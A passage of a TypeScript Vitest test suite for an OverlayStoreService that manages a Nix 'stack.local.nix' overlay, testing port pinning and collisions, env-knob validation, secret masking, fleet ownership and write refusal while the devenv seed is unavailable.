    const { overlay } = await setupPrePinned();

    expect(overlay.stackConfig().servicePorts.find((p) => p.key === 'postgres')?.value).toBe(5433);
  });

  it('keeps the pin when the patch omits the port, because absent means untouched', async () => {
    const { overlay, path } = await setupPrePinned();

    await overlay.setStackConfig({ entries: {} });

    expect(readFileSync(path, 'utf8')).toContain('ports.postgres = 5433;');
  });

  it('drops the pin when the patch reverts the port explicitly', async () => {
    const { overlay, path } = await setupPrePinned();

    await overlay.setStackConfig({ entries: { 'ports.postgres': null } });

    expect(readFileSync(path, 'utf8')).not.toContain('ports.postgres');
    expect(overlay.stackConfig().servicePorts.find((p) => p.key === 'postgres')?.value).toBe(5432);
  });

  it('refuses an out-of-range port and leaves the pin it already had alone', async () => {
    const { overlay, path } = await setupPrePinned();

    const res = await overlay.setStackConfig({ entries: { 'ports.postgres': '99999' } });

    expect(res.rejected).toEqual([{ path: 'ports.postgres', reason: 'not-coercible', detail: 'port' }]);
    expect(readFileSync(path, 'utf8')).toContain('ports.postgres = 5433;');
  });

  it('refuses a port that is not a number at all', async () => {
    const { overlay } = await setupPrePinned();

    const res = await overlay.setStackConfig({ entries: { 'ports.postgres': 'later' } });

    expect(res.rejected[0]).toMatchObject({ reason: 'not-coercible' });
  });

  it('keeps the pin on a save that carries no ports object at all', async () => {
    const { overlay, path } = await setupPrePinned();

    await overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } });

    expect(readFileSync(path, 'utf8')).toContain('ports.postgres = 5433;');
  });

  it('reports a pre-existing pin as applied and a default-valued port as neither', async () => {
    const { overlay } = await setupPrePinned();

    const res = await overlay.setStackConfig({ entries: { 'ports.postgres': '5433', 'ports.redis': '6379' } });

    expect(res.applied).toContain('ports.postgres');
    expect(res.applied).not.toContain('ports.redis');
    expect(res.rejected.map((r) => r.path)).toEqual([]);
  });
});

describe('OverlayStoreService.configTree', () => {
  it('publishes the raw nix path, which is the one devenv eval and BROKKR_CFG_ both resolve', async () => {
    const { overlay } = await setupWithRoot();
    const paths = overlay.configTree().entries.map((e) => e.path);

    expect(paths).toContain('stackDefaults.hub.LOG_LEVEL');
    expect(paths).toContain('ports.postgres');
    expect(paths).not.toContain('hub.LOG_LEVEL');
  });

  it('publishes an apply class for every writable entry, so no saveable row is unclassified', async () => {
    const { overlay } = await setupWithRoot();

    const unclassified = overlay.configTree().entries.filter((e) => e.writable && e.applyClass === null);

    expect(unclassified.map((e) => e.path)).toEqual([]);
  });

  it('reports the effective value against the pre-override default', async () => {
    const { overlay } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { 'stackDefaults.hub.LOG_LEVEL': 'warn', 'ports.postgres': '5433' } });

    const entries = overlay.configTree().entries;

    expect(entries.find((e) => e.path === 'stackDefaults.hub.LOG_LEVEL')).toMatchObject({
      value: 'warn',
      default: 'debug',
    });
    expect(entries.find((e) => e.path === 'ports.postgres')).toMatchObject({ value: '5433', default: '5432' });
  });

  it('reports the same value for a knob as the stack editor does', async () => {
    const { overlay } = await setupWithRoot();
    const tree = new Map(overlay.configTree().entries.map((e) => [e.path, e.value]));

    for (const group of ['hub', 'spoke'] as const) {
      for (const k of overlay.stackConfig().knobs[group]) {
        expect(tree.get(k.path)).toBe(k.default);
      }
    }
  });

  it('resolves a derived path the eval declares no value for', async () => {
    vi.stubEnv('HUB_REPO_PATH', '/checkouts/boss');
    const { overlay } = await setupWithRoot();

    expect(overlay.configTree().entries.find((e) => e.path === 'stackDefaults.hub.HUB_REPO_PATH')?.value).toBe(
      '/checkouts/boss',
    );
  });

  it('reads an option path from its own provenance files', async () => {
    const { overlay } = await setupWithRoot();

    expect(overlay.configTree().entries.find((e) => e.path === 'ports.postgres')?.definedIn).toEqual([
      'devenv/modules/ports.nix',
    ]);
  });

  it('derives the planes from the enabled vm nodes and the saved machines', async () => {
    const zones = {
      'sim-zone': { index: 0, bridges: 1, nodes: { 'gpu-1': { index: 0, enable: false }, 'gpu-2': { index: 1 } } },
    };
    const baremetal = { iface: 'enp35s0', arch: 'amd64', nodes: { 'metal-1': { index: 0, bmc_ip: '10.0.0.1' } } };

    seedEval.stdout = evalSeedJson({ fleet: { zones, baremetal } });
    expect((await setupWithRoot()).overlay.planes()).toEqual({ vm: true, baremetal: true });

    seedEval.stdout = evalSeedJson({
      fleet: {
        zones: { 'sim-zone': { ...zones['sim-zone'], nodes: { 'gpu-1': { index: 0, enable: false } } } },
        baremetal,
      },
    });
    expect((await setupWithRoot()).overlay.planes()).toEqual({ vm: false, baremetal: true });

    seedEval.stdout = evalSeedJson({ fleet: { zones } });
    expect((await setupWithRoot()).overlay.planes()).toEqual({ vm: true, baremetal: false });

    seedEval.stdout = evalSeedJson({ fleet: { zones, baremetal: { ...baremetal, nodes: {} } } });
    expect((await setupWithRoot()).overlay.planes()).toEqual({ vm: true, baremetal: false });
  });

  it('ignores a tombstoned bare-metal node when deriving the plane', async () => {
    const zones = { 'sim-zone': { index: 0, bridges: 1, nodes: { 'gpu-1': { index: 0 } } } };
    seedEval.stdout = evalSeedJson({
      fleet: {
        zones,
        baremetal: { iface: 'enp35s0', arch: 'amd64', nodes: { 'metal-1': { index: 0, enable: false } } },
      },
    });

    expect((await setupWithRoot()).overlay.planes()).toEqual({ vm: true, baremetal: false });
  });

  it('reports fleet.autoStart from the eval, not the catalog default', async () => {
    seedEval.stdout = evalSeedJson({ fleet: { autoStart: false } });
    const { overlay } = await setupWithRoot();

    const entry = overlay.configTree().entries.find((e) => e.path === 'fleet.autoStart');
    expect(entry?.value).toBe('false');
    expect(entry?.value).not.toBe(String(entry?.default));
  });

  it('serves fleet.autoStart writable:false and still refuses its write as no-writer', async () => {
    const { overlay } = await setupWithRoot();

    expect(overlay.configTree().entries.find((e) => e.path === 'fleet.autoStart')?.writable).toBe(false);
    const res = await overlay.setStackConfig({ entries: { 'fleet.autoStart': 'false' } });
    expect(res.rejected).toEqual([{ path: 'fleet.autoStart', reason: 'no-writer' }]);
  });

  it('reads an env knob from both the defaults block and the overrides block', async () => {
    const { overlay } = await setupWithRoot();

    expect(overlay.configTree().entries.find((e) => e.path === 'stackDefaults.hub.LOG_LEVEL')?.definedIn).toEqual([
      'devenv/modules/hub.nix',
      'devenv/stack.local.nix',
    ]);
  });

  it('configTree names stack.local.nix as the winning definition for a knob saved since the last seed', async () => {
    const { overlay } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { 'ports.postgres': '5433' } });

    expect(overlay.configTree().entries.find((e) => e.path === 'ports.postgres')?.definedIn).toEqual([
      'devenv/modules/ports.nix',
      'stack.local.nix',
    ]);
  });

  it('configTree drops stack.local.nix from definedIn after a revert, before the reseed lands', async () => {
    const { overlay } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { 'stackDefaults.hub.LOG_LEVEL': null } });

    expect(overlay.configTree().entries.find((e) => e.path === 'stackDefaults.hub.LOG_LEVEL')?.definedIn).toEqual([
      'devenv/modules/hub.nix',
    ]);
  });

  it('configTree serves the seeded definedIn again once the reseed lands', async () => {
    const { overlay } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { 'ports.postgres': '5433' } });
    overlay.configTree();
    await overlay.reseed();

    expect(overlay.configTree().entries.find((e) => e.path === 'ports.postgres')?.definedIn).toEqual([
      'devenv/modules/ports.nix',
    ]);
  });

  it('masks a secret in both the value and the default', async () => {
    const { overlay } = await setupWithRoot();

    expect(overlay.configTree().entries.find((e) => e.path === 'identity.pg.password')).toMatchObject({
      secret: true,
      value: '***',
      default: '***',
    });
  });

  it('names the pinning variable and leaves it off the unpinned rows', async () => {
    seedEval.stdout = evalSeedJson({ envPins: { 'lan.expose': 'BROKKR_LAN_EXPOSE' } });
    const { overlay } = await setupWithRoot();
    const entries = overlay.configTree().entries;

    expect(entries.find((e) => e.path === 'lan.expose')?.pinnedBy).toBe('BROKKR_LAN_EXPOSE');
    expect(entries.find((e) => e.path === 'ports.postgres')).not.toHaveProperty('pinnedBy');
  });

  it('returns an empty tree rather than catalog guesses while unseeded', async () => {
    seedEval.error = new Error('devenv eval failed');
    const { overlay } = setupUnseeded();
    await overlay.reseed();

    expect(overlay.configTree()).toEqual({ seeded: false, entries: [] });
  });
});

describe('OverlayStoreService.baremetalNodesByZone', () => {
  it('groups saved bare-metal machines by their zone with the first zone as the default', async () => {
    seedEval.stdout = evalSeedJson({
      fleet: {
        zones: {
          'zone-b': { index: 1, bridges: 1 },
          'zone-a': { index: 0, bridges: 1, nodes: { 'gpu-1': { index: 0 } } },
        },
        baremetal: {
          iface: 'enp35s0',
          arch: 'amd64',
          nodes: {
            'metal-1': { index: 0, bmc_ip: '10.0.0.1', zone: null },
            'metal-2': { index: 1, bmc_ip: '10.0.0.2', zone: 'zone-b' },
            'metal-3': { index: 2, bmc_ip: '10.0.0.3', enable: false },
          },
        },
      },
    });
    const { overlay } = await setupWithRoot();

    expect(overlay.baremetalNodesByZone()).toEqual({ 'zone-a': ['metal-1'], 'zone-b': ['metal-2'] });
    expect(overlay.fleetNodesByZone()).toEqual({ 'zone-a': ['gpu-1'], 'zone-b': [] });
  });
});

describe('OverlayStoreService.setStackConfig — applied/rejected reporting', () => {
  it('refuses a port another listener on the slot already holds and arms no recreate', async () => {
    const { overlay } = await setupWithRoot();
    applyEverything(overlay);
    const res = await overlay.setStackConfig({ entries: { 'ports.mailpitWeb': '10902' } });

    expect(res.rejected).toEqual([
      { path: 'ports.mailpitWeb', reason: 'not-coercible', detail: 'port 10902 is already thanosHttp' },
    ]);
    expect(res.applied).not.toContain('ports.mailpitWeb');
    expect(overlay.stackPending({ status: 'idle' }).rebindArmed).toBe(false);
    expect(overlay.stackConfig().servicePorts.find((p) => p.key === 'mailpitWeb')?.value).toBe(8025);
    expect(overlay.stackPending({ status: 'idle' }).savedNotApplied.paths).not.toContain('ports.mailpitWeb');
  });

  it('refuses a port a bridge already listens on', async () => {
    const { overlay } = await setupWithRoot();
    const res = await overlay.setStackConfig({ entries: { 'ports.redis': '9082' } });

    expect(res.rejected).toEqual([
      { path: 'ports.redis', reason: 'not-coercible', detail: 'port 9082 is already spoke gRPC' },
    ]);
  });

  it('lets two editable ports swap in one save', async () => {
    const { overlay } = await setupWithRoot();
    const res = await overlay.setStackConfig({ entries: { 'ports.postgres': '6379', 'ports.redis': '5432' } });

    expect(res.rejected).toEqual([]);
    expect(res.applied).toEqual(['ports.postgres', 'ports.redis']);
  });

  it('still applies the other entries of a save with one collision', async () => {
    const { overlay } = await setupWithRoot();
    const res = await overlay.setStackConfig({
      entries: { 'ports.mailpitWeb': '10902', 'stackDefaults.hub.LOG_LEVEL': 'info' },
    });

    expect(res.applied).toEqual(['stackDefaults.hub.LOG_LEVEL']);
    expect(res.rejected.map((r) => r.path)).toEqual(['ports.mailpitWeb']);
  });

  it('serves the seeded definedIn for a refused port', async () => {
    const { overlay } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { 'ports.mailpitWeb': '10902' } });

    expect(overlay.configTree().entries.find((e) => e.path === 'ports.mailpitWeb')?.definedIn).toEqual([]);
  });
  it('reports an unknown hub env key as rejected', async () => {
    const { overlay } = await setupWithRoot();
    const res = await overlay.setStackConfig({ entries: { 'stackDefaults.hub.NOPE': 'x' } });
    expect(res.rejected.map((r) => r.path)).toContain('stackDefaults.hub.NOPE');
    expect(res.applied).not.toContain('stackDefaults.hub.NOPE');
  });

  it('applies a known non-blank hub env key', async () => {
    const { overlay } = await setupWithRoot();
    const res = await overlay.setStackConfig({ entries: { 'stackDefaults.hub.LOG_LEVEL': 'info' } });
    expect(res.applied).toContain('stackDefaults.hub.LOG_LEVEL');
  });

  it('reports a write that lands back on the declared default in neither array', async () => {
    const { overlay } = await setupWithRoot();
    const res = await overlay.setStackConfig({ entries: { 'identity.pg.user': null } });
    expect(res.applied).not.toContain('identity.pg.user');
    expect(res.rejected.map((r) => r.path)).not.toContain('identity.pg.user');
  });

  it('reports an env key the patch set as applied, whatever the value', async () => {
    const { overlay } = await setupWithRoot();
    const res = await overlay.setStackConfig({ entries: { 'stackDefaults.hub.LOG_LEVEL': '   ' } });
    expect(res.applied).toEqual(['stackDefaults.hub.LOG_LEVEL']);
  });

  it('applies a known non-blank spoke env key and rejects an unknown spoke key', async () => {
    const { overlay } = await setupWithRoot();
    const res = await overlay.setStackConfig({
      entries: { 'stackDefaults.spoke.LIFECYCLE_WORKER_CONCURRENCY': '5', 'stackDefaults.spoke.NOPE': 'x' },
    });
    expect(res.applied).toContain('stackDefaults.spoke.LIFECYCLE_WORKER_CONCURRENCY');
    expect(res.rejected.map((r) => r.path)).toContain('stackDefaults.spoke.NOPE');
  });

  it('rejects a blank number knob rather than storing the zero the type would coerce it to', async () => {
    const { overlay } = await setupWithRoot();
    const res = await overlay.setStackConfig({ entries: { 'stackDefaults.spoke.LIFECYCLE_WORKER_CONCURRENCY': '' } });
    expect(res.rejected).toContainEqual({
      path: 'stackDefaults.spoke.LIFECYCLE_WORKER_CONCURRENCY',
      reason: 'not-coercible',
      detail: 'number',
    });
    expect(res.applied).not.toContain('stackDefaults.spoke.LIFECYCLE_WORKER_CONCURRENCY');
  });

  it('rejects a blank port rather than binding nothing on port zero', async () => {
    const { overlay } = await setupWithRoot();
    const res = await overlay.setStackConfig({ entries: { 'ports.postgres': '' } });
    expect(res.rejected).toContainEqual({ path: 'ports.postgres', reason: 'not-coercible', detail: 'port' });
    expect(res.applied).not.toContain('ports.postgres');
  });

  it('applies a valid editable port', async () => {
    const { overlay } = await setupWithRoot();
    const res = await overlay.setStackConfig({ entries: { 'ports.postgres': '5433' } });
    expect(res.applied).toContain('ports.postgres');
  });

  it('lists a default-valued editable port in neither array', async () => {
    const { overlay } = await setupWithRoot();
    const res = await overlay.setStackConfig({ entries: { 'ports.postgres': '5432' } });
    expect(res.applied).not.toContain('ports.postgres');
    expect(res.rejected.map((r) => r.path)).not.toContain('ports.postgres');
  });

  it('rejects a read-only observability port and an unknown port key', async () => {
    const { overlay } = await setupWithRoot();
    const res = await overlay.setStackConfig({ entries: { 'ports.grafana': '4300', 'ports.bogus': '1234' } });
    expect(res.rejected.map((r) => r.path)).toEqual(expect.arrayContaining(['ports.grafana', 'ports.bogus']));
    expect(res.applied).not.toContain('ports.grafana');
  });

  it('rejects a pinned env key and leaves it out of the overlay', async () => {
    seedEval.stdout = evalSeedJson({ envPins: { 'stackDefaults.hub.LOG_LEVEL': 'BROKKR_HUB_LOG_LEVEL' } });
    const { overlay, dir } = await setupWithRoot();

    const res = await overlay.setStackConfig({ entries: { 'stackDefaults.hub.LOG_LEVEL': 'info' } });

    expect(res.rejected.map((r) => r.path)).toContain('stackDefaults.hub.LOG_LEVEL');
    expect(res.applied).not.toContain('stackDefaults.hub.LOG_LEVEL');
    expect(readFileSync(join(dir, 'stack.local.nix'), 'utf8')).not.toContain('LOG_LEVEL');
  });

  it('still writes the unpinned siblings of a pinned env key', async () => {
    seedEval.stdout = evalSeedJson({ envPins: { 'stackDefaults.hub.LOG_LEVEL': 'BROKKR_HUB_LOG_LEVEL' } });
    const { overlay, dir } = await setupWithRoot();

    const res = await overlay.setStackConfig({
      entries: { 'stackDefaults.hub.LOG_LEVEL': 'info', 'stackDefaults.hub.AUTH_BYPASS_ENABLED': 'false' },
    });

    expect(res.applied).toEqual(['stackDefaults.hub.AUTH_BYPASS_ENABLED']);
    expect(readFileSync(join(dir, 'stack.local.nix'), 'utf8')).toContain('"AUTH_BYPASS_ENABLED" = "false";');
  });

  it('rejects a pinned port and keeps its effective value', async () => {
    seedEval.stdout = evalSeedJson({ envPins: { 'ports.postgres': 'BROKKR_PORT_POSTGRES' } });
    const { overlay, dir } = await setupWithRoot();

    const res = await overlay.setStackConfig({ entries: { 'ports.postgres': '5433' } });

    expect(res.rejected.map((r) => r.path)).toContain('ports.postgres');
    expect(readFileSync(join(dir, 'stack.local.nix'), 'utf8')).not.toContain('ports.postgres');
    expect(overlay.stackConfig().servicePorts.find((p) => p.key === 'postgres')?.value).toBe(5432);
  });

  it('writes no line for a pinned fixed-shape field it refused to change', async () => {
    seedEval.stdout = evalSeedJson({ envPins: { 'lan.expose': 'BROKKR_LAN_EXPOSE' } });
    const { overlay, dir } = await setupWithRoot();

    const res = await overlay.setStackConfig({ entries: { 'lan.expose': 'true' } });

    expect(res.rejected.map((r) => r.path)).toContain('lan.expose');
    expect(readFileSync(join(dir, 'stack.local.nix'), 'utf8')).not.toContain('lan.expose');
  });

  it('writes a line for a fixed-shape field only once it differs from the declared default', async () => {
    const { overlay, dir } = await setupWithRoot();

    await overlay.setStackConfig({ entries: { 'lan.expose': 'true' } });

    expect(readFileSync(join(dir, 'stack.local.nix'), 'utf8')).toContain('lan.expose = true;');
  });

  it('rejects a pinned path and names the variable holding it', async () => {
    seedEval.stdout = evalSeedJson({ envPins: { 'lan.expose': 'BROKKR_LAN_EXPOSE' } });
    const { overlay } = await setupWithRoot();

    const res = await overlay.setStackConfig({ entries: { 'lan.expose': 'true' } });

    expect(res.rejected).toEqual([{ path: 'lan.expose', reason: 'pinned', detail: 'BROKKR_LAN_EXPOSE' }]);
    expect(res.applied).toEqual([]);
  });

  it('reports a telemetry save as applied, the same rule every other family follows', async () => {
    const { overlay } = await setupWithRoot();
    const res = await overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } });
    expect(res.applied).toEqual(['telemetry.enable']);
    expect(res.rejected).toEqual([]);
  });

  it('reports a telemetry save that restores the default in neither array', async () => {
    const { overlay } = await setupWithRoot();
    const res = await overlay.setStackConfig({ entries: { 'telemetry.enable': 'false' } });
    expect(res.applied).toEqual([]);
    expect(res.rejected).toEqual([]);
  });
});

describe('OverlayStoreService — a reseed that fails after an earlier success stops trusting the mirror', () => {
  const OWNED_OVERLAY = [
    '{ ... }:',
    '{',
    '  ports.postgres = 5433;',
    '  fleet.zones."sim-zone".nodes."gpu-1" = { "index" = 0; };',
    '}',
    '',
  ].join('\n');

  async function setupSeededThenFailed(): Promise<{ overlay: OverlayStoreService; path: string }> {
    seedEval.stdout = JSON.stringify({ identity: { pg: { user: 'seededuser' } } });
    const { overlay, dir } = setupUnseeded();
    await overlay.reseed();
    const path = join(dir, 'stack.local.nix');
    writeFileSync(path, OWNED_OVERLAY);
    seedEval.error = new Error('devenv eval failed');
    await overlay.reseed();
    return { overlay, path };
  }

  it('refuses the write and leaves stack.local.nix byte-unchanged', async () => {
    const { overlay, path } = await setupSeededThenFailed();
    const before = readFileSync(path);

    await expect(overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } })).rejects.toThrow(
      ServiceUnavailableException,
    );
    expect(readFileSync(path).equals(before)).toBe(true);
  });

  it('keeps serving the last successful values rather than bare defaults', async () => {
    const { overlay } = await setupSeededThenFailed();

    expect(overlay.stackConfig().identity.pg.user).toBe('seededuser');
  });
});

describe('OverlayStoreService — writes are refused while the devenv seed has never succeeded', () => {
  const EXISTING_OVERLAY = [
    '{ ... }:',
    '{',
    '  ports.postgres = 5433;',
    '  fleet.zones."sim-zone".nodes."gpu-1" = { "index" = 0; };',
    '}',
    '',
  ].join('\n');

  async function setupFailedSeed(): Promise<{ overlay: OverlayStoreService; path: string }> {
    seedEval.error = new Error('devenv eval failed: $ devenv init');
    const { overlay, dir } = setupUnseeded();
    const path = join(dir, 'stack.local.nix');
    writeFileSync(path, EXISTING_OVERLAY);
    await overlay.reseed();
    return { overlay, path };
  }

  it('setStackConfig throws ServiceUnavailableException and leaves stack.local.nix byte-unchanged', async () => {
    const { overlay, path } = await setupFailedSeed();
    const before = readFileSync(path);

    await expect(overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } })).rejects.toThrow(
      ServiceUnavailableException,
    );
    expect(readFileSync(path).equals(before)).toBe(true);
  });

  it('setFleetConfig throws ServiceUnavailableException and leaves stack.local.nix byte-unchanged', async () => {
    const { overlay, path } = await setupFailedSeed();
    const before = readFileSync(path);

    expect(() => overlay.setFleetConfig({ nodes: [{ name: 'cpu-1', spec: { cpus: 2 } }] })).toThrow(
      ServiceUnavailableException,
    );
    expect(readFileSync(path).equals(before)).toBe(true);
  });

  it('keeps serving defaults on the read paths while refusing the writes', async () => {
    const { overlay } = await setupFailedSeed();

    expect(overlay.stackConfig().topology).toEqual({ zones: 0, bridges: 0 });
    expect(overlay.counts()).toEqual({ hub: 1, spoke: 1 });
    expect(overlay.fleetConfig()).toBeNull();
    expect(overlay.fleetZones()).toEqual(['sim-zone']);
    expect(overlay.labBridges()).toEqual([]);
    expect(overlay.stackSummary().lifecycleWorkerConcurrency).toBe(1);
  });

  it('renders no editable service ports while unseeded rather than inventing Nix defaults', async () => {
    const { overlay } = await setupFailedSeed();

    const cfg = overlay.stackConfig();

    expect(cfg.servicePorts).toEqual([]);
    expect(cfg.identity).toEqual({
      pg: { user: '', password: '', db: '' },
      orgId: '',
      redis: { password: '' },
      mailpit: { password: '' },
    });
    expect(cfg.lan).toEqual({ mode: 'loopback', bindAddress: '', publicHost: '', datastoreAuth: true, expose: false });
  });

  it('accepts a save again once a later reseed succeeds', async () => {
    const { overlay, path } = await setupFailedSeed();
    seedEval.error = null;
    await overlay.reseed();

    await overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } });

    expect(readFileSync(path, 'utf8')).toContain('telemetry.enable = true;');
  });

  it('recovers from the read path alone, with no write attempted', async () => {
    const { overlay, path } = await setupFailedSeed();
    seedEval.error = null;

    overlay.stackConfig();
    await vi.waitFor(() => expect(overlay.stackConfig().seeded).toBe(true));

    await overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } });
    expect(readFileSync(path, 'utf8')).toContain('telemetry.enable = true;');
  });
});

describe('OverlayStoreService.renderOverlay — a stack save never pins the committed base fleet', () => {
  const BASE_ZONES = { 'sim-zone': { index: 0, bridges: 1, nodes: { 'gpu-1': { index: 0, cpus: 4 } } } };

  async function setupBaremetalBase(): Promise<{ overlay: OverlayStoreService; path: string }> {
    seedEval.stdout = evalSeedJson({ fleet: { zones: BASE_ZONES } });
    const { overlay, dir } = await setupWithRoot();
    return { overlay, path: join(dir, 'stack.local.nix') };
  }

  async function setupOwnedBaremetal(): Promise<{ overlay: OverlayStoreService; path: string }> {
    seedEval.stdout = JSON.stringify({
      fleet: {
        zones: BASE_ZONES,
        baremetal: { iface: 'enp35s0', arch: 'amd64', nodes: { 'metal-1': { index: 0, bmc_ip: '10.0.0.1' } } },
      },
    });
    const { overlay, dir } = setupUnseeded();
    const path = join(dir, 'stack.local.nix');
    writeFileSync(path, '{ ... }:\n{\n  fleet.baremetal.iface = "enp35s0";\n}\n');
    await overlay.reseed();
    return { overlay, path };
  }

  it('writes no fleet line at all on a plain save over an unowned baremetal base', async () => {
    const { overlay, path } = await setupBaremetalBase();

    await overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } });

    expect(readFileSync(path, 'utf8')).not.toContain('fleet.');
  });

  it('still writes no fleet line on a second save', async () => {
    const { overlay, path } = await setupBaremetalBase();
    await overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } });

    await overlay.setStackConfig({ entries: { 'telemetry.enable': 'false' } });

    expect(readFileSync(path, 'utf8')).not.toContain('fleet.');
    expect(overlay.fleetCustomized()).toBe(false);
  });

  it('round-trips the bare-metal section on a plain save of an owned bare-metal fleet', async () => {
    const { overlay, path } = await setupOwnedBaremetal();

    await overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } });

    const out = readFileSync(path, 'utf8');
    expect(out).not.toMatch(/fleet\.mode/);
    expect(out).toContain('fleet.baremetal.iface = "enp35s0";');
    expect(out).toContain('fleet.baremetal.nodes."metal-1"');
    expect(out).toContain('fleet.zones."sim-zone".nodes."gpu-1"');
  });

  it('persists a vm-only setFleetConfig over the base without a bare-metal section', async () => {
    const { overlay, path } = await setupBaremetalBase();

    overlay.setFleetConfig({ nodes: [{ name: 'gpu-1', spec: { cpus: 4 } }] });

    const out = readFileSync(path, 'utf8');
    expect(out).not.toContain('fleet.baremetal');
    expect(out).toContain('fleet.zones."sim-zone".nodes."gpu-1"');
  });
});

describe('OverlayStoreService.seedMirror — ownership is adopted from a topology declaration, not any fleet key', () => {
  const BASE_FLEET = {
    zones: { 'sim-zone': { index: 0, bridges: 1, nodes: { 'gpu-1': { index: 0, cpus: 4 } } } },
  };

  async function seedAgainst(overlayText: string): Promise<{ overlay: OverlayStoreService; path: string }> {
    seedEval.stdout = JSON.stringify({ fleet: { ...BASE_FLEET, autoStart: false } });
    const { overlay, dir } = setupUnseeded();
    const path = join(dir, 'stack.local.nix');
    writeFileSync(path, overlayText);
    await overlay.reseed();
    return { overlay, path };
  }

  it('ignores a fleet.autoStart line that declares no topology', async () => {
    const { overlay, path } = await seedAgainst('{ ... }:\n{\n  fleet.autoStart = false;\n}\n');

    await overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } });

    expect(overlay.fleetCustomized()).toBe(false);
    expect(readFileSync(path, 'utf8')).not.toContain('fleet.zones');
  });

  it('still adopts ownership from an overlay that declares fleet.zones', async () => {
    const { overlay, path } = await seedAgainst(
      '{ ... }:\n{\n  fleet.zones."sim-zone".nodes."gpu-1" = { "cpus" = 4; };\n}\n',
    );

    await overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } });

    expect(overlay.fleetCustomized()).toBe(true);
    expect(readFileSync(path, 'utf8')).toContain('fleet.zones."sim-zone".nodes."gpu-1"');
  });

  it('still adopts ownership from a hand-written fleet.nodes overlay', async () => {
    const { overlay, path } = await seedAgainst('{ ... }:\n{\n  fleet.nodes."gpu-1" = { "cpus" = 4; };\n}\n');

    await overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } });

    expect(overlay.fleetCustomized()).toBe(true);
    expect(readFileSync(path, 'utf8')).toContain('fleet.zones."sim-zone".nodes."gpu-1"');
  });
});

describe('OverlayStoreService.bmUplink — W4 uplink resolution', () => {
  const METAL = { 'metal-1': { bmc_ip: '10.0.0.1' } };

  it('returns the iface + live IPv4 when a machine is saved', () => {
    const overlay = makeOverlay();
    vi.spyOn(overlay, 'planes').mockReturnValue({ vm: true, baremetal: true });
    vi.spyOn(overlay, 'baremetalConfig').mockReturnValue({ nics: ['eth0'], arch: 'amd64', nodes: METAL });
    nicState.value = { eth0: [{ family: 'IPv4', address: '10.0.0.5', internal: false, cidr: '10.0.0.5/24' }] };
    expect(overlay.bmUplink()).toEqual({ iface: 'eth0', ip: '10.0.0.5', cidr: '10.0.0.5/24' });
  });

  it('bmUplink carries the nic cidr', () => {
    const overlay = makeOverlay();
    vi.spyOn(overlay, 'planes').mockReturnValue({ vm: true, baremetal: true });
    vi.spyOn(overlay, 'baremetalConfig').mockReturnValue({ nics: ['ens2'], arch: 'amd64', nodes: METAL });
    nicState.value = { ens2: [{ family: 'IPv4', address: '172.16.12.60', internal: false, cidr: '172.16.12.60/22' }] };
    expect(overlay.bmUplink()).toEqual({ iface: 'ens2', ip: '172.16.12.60', cidr: '172.16.12.60/22' });
  });

  it('bmUplink reports a null cidr when the nic has no mask', () => {
    const overlay = makeOverlay();
    vi.spyOn(overlay, 'planes').mockReturnValue({ vm: true, baremetal: true });
    vi.spyOn(overlay, 'baremetalConfig').mockReturnValue({ nics: ['tun0'], arch: 'amd64', nodes: METAL });
    nicState.value = { tun0: [{ family: 'IPv4', address: '10.8.0.2', internal: false, cidr: null }] };
    expect(overlay.bmUplink()).toEqual({ iface: 'tun0', ip: '10.8.0.2', cidr: null });
  });

  it('is null when no machine is saved', () => {
    const overlay = makeOverlay();
    vi.spyOn(overlay, 'planes').mockReturnValue({ vm: true, baremetal: false });
    vi.spyOn(overlay, 'baremetalConfig').mockReturnValue({ nics: ['eth0'], arch: 'amd64', nodes: {} });
    nicState.value = { eth0: [{ family: 'IPv4', address: '10.0.0.5', internal: false }] };
    expect(overlay.bmUplink()).toBeNull();
  });

  it('is null when no NIC is configured', () => {
    const overlay = makeOverlay();
    vi.spyOn(overlay, 'planes').mockReturnValue({ vm: true, baremetal: true });
    vi.spyOn(overlay, 'baremetalConfig').mockReturnValue({ nics: [], arch: 'amd64', nodes: METAL });
    expect(overlay.bmUplink()).toBeNull();
  });

  it('is null when the NIC has no IPv4', () => {
    const overlay = makeOverlay();
    vi.spyOn(overlay, 'planes').mockReturnValue({ vm: true, baremetal: true });
    vi.spyOn(overlay, 'baremetalConfig').mockReturnValue({ nics: ['eth0'], arch: 'amd64', nodes: METAL });
    nicState.value = { eth0: [] };
    expect(overlay.bmUplink()).toBeNull();
  });
});

describe('OverlayStoreService — abandoned pre-fix overlay', () => {
  it('warns when a stack.local.nix survives at the old devenv/ path', () => {
    const { overlay, dir } = setupUnseeded();
    mkdirSync(join(dir, 'devenv'));
    writeFileSync(join(dir, 'devenv', 'stack.local.nix'), 'stackOverrides.hub = { "LOG_LEVEL" = "debug"; };\n');
    const warn = vi.spyOn(Logger.prototype, 'warn').mockImplementation(() => {});
    overlay.onModuleInit();
    expect(warn.mock.calls.flat().join(' ')).toContain(join(dir, 'devenv', 'stack.local.nix'));
    warn.mockRestore();
  });

  it('stays quiet when no old-path overlay exists', () => {
    const { overlay } = setupUnseeded();
    const warn = vi.spyOn(Logger.prototype, 'warn').mockImplementation(() => {});
    overlay.onModuleInit();
    expect(warn.mock.calls.flat().join(' ')).not.toContain('stale overlay');
    warn.mockRestore();
  });
});

describe('OverlayStoreService.setStackSlot — mirror rebase with registry conflict detection', () => {
  const OWNED_FLEET = { zones: { 'sim-zone': { index: 0, bridges: 1, nodes: { 'gpu-1': { index: 0, cpus: 4 } } } } };

  function emptyRegistry(): StackRegistryClient {
    const dir = mkdtempSync(join(tmpdir(), 'stack-registry-'));
    createdDirs.push(dir);
    return new StackRegistryClient(dir);
  }

  async function setupOwned(opts: { registry?: StackRegistryClient; slot?: number } = {}): Promise<{
